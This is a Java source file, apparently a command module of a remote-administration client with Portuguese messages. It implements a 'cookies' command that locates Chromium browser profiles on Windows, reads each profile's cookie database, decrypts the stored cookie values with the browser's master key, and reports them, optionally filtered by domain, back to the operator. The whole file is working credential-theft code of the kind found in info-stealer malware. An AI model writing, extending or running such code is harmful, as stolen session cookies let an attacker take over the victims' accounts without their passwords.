package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.sql.Connection;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.List;

public class ClientCommandCookies extends ClientCommand {

    public ClientCommandCookies() {
        super("cookies");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Disponível apenas no Windows.");
            return;
        }

        String domainFilter = input.isEmpty() ? null : input.trim().toLowerCase();
        msg("> Extraindo cookies dos navegadores" + (domainFilter != null ? " (filtro: " + domainFilter + ")" : "") + "...\n");

        List<ClientBrowserUtils.BrowserProfile> browsers = ClientBrowserUtils.findChromiumBrowsers();
        if (browsers.isEmpty()) {
            msg("Nenhum navegador Chromium encontrado.");
            return;
        }

        int totalCookies = 0;

        for (ClientBrowserUtils.BrowserProfile browser : browsers) {
            byte[] masterKey = ClientBrowserUtils.getMasterKey(browser.userDataPath);
            List<String> profiles = ClientBrowserUtils.findProfiles(browser.userDataPath);

            for (String profile : profiles) {
                String profilePath = profile.isEmpty() ? browser.userDataPath : browser.userDataPath + "\\" + profile;
                String cookiesPath = profilePath + "\\Network\\Cookies";

                if (!new java.io.File(cookiesPath).exists()) {
                    cookiesPath = profilePath + "\\Cookies";
                }

                Connection conn = ClientBrowserUtils.connectDb(cookiesPath);
                if (conn == null) continue;

                Statement stmt = null;
                ResultSet rs = null;
                try {
                    stmt = conn.createStatement();
                    String query;
                    if (domainFilter != null) {
                        query = "SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly " +
                                "FROM cookies WHERE lower(host_key) LIKE '%" + domainFilter.replace("'", "''") + "%' " +
                                "ORDER BY host_key LIMIT 200";
                    } else {
                        query = "SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly " +
                                "FROM cookies ORDER BY host_key LIMIT 100";
                    }

                    rs = stmt.executeQuery(query);

                    StringBuilder sb = new StringBuilder();
                    sb.append("=== ").append(browser.name);
                    if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
                    sb.append(" ===\n");

                    int count = 0;
                    String lastHost = "";
                    while (rs.next()) {
                        String host = rs.getString("host_key");
                        String name = rs.getString("name");
                        byte[] encValue = rs.getBytes("encrypted_value");
                        String path = rs.getString("path");
                        int secure = rs.getInt("is_secure");
                        int httpOnly = rs.getInt("is_httponly");

                        String value = ClientBrowserUtils.decryptValue(encValue, masterKey);

                        if (!host.equals(lastHost)) {
                            sb.append("\n  [").append(host).append("]\n");
                            lastHost = host;
                        }

                        sb.append("    ").append(name).append(" = ").append(truncate(value, 60));
                        if (secure == 1) sb.append(" [Secure]");
                        if (httpOnly == 1) sb.append(" [HttpOnly]");
                        sb.append("\n");
                        count++;
                    }

                    if (count > 0) {
                        sb.append("\n  Total: ").append(count).append(" cookies\n");
                        msg(sb.toString());
                        totalCookies += count;
                    }
                } catch (Exception e) {
                    msg("  Erro ao ler cookies " + browser.name + ": " + e.getMessage());
                } finally {
                    ClientBrowserUtils.closeQuietly(rs);
                    ClientBrowserUtils.closeQuietly(stmt);
                    ClientBrowserUtils.closeQuietly(conn);
                }
            }
        }

        msg("> Total: " + totalCookies + " cookies extraídos");
    }

    private String truncate(String s, int max) {
        if (s == null) return "";
        return s.length() > max ? s.substring(0, max) + "..." : s;
    }
}
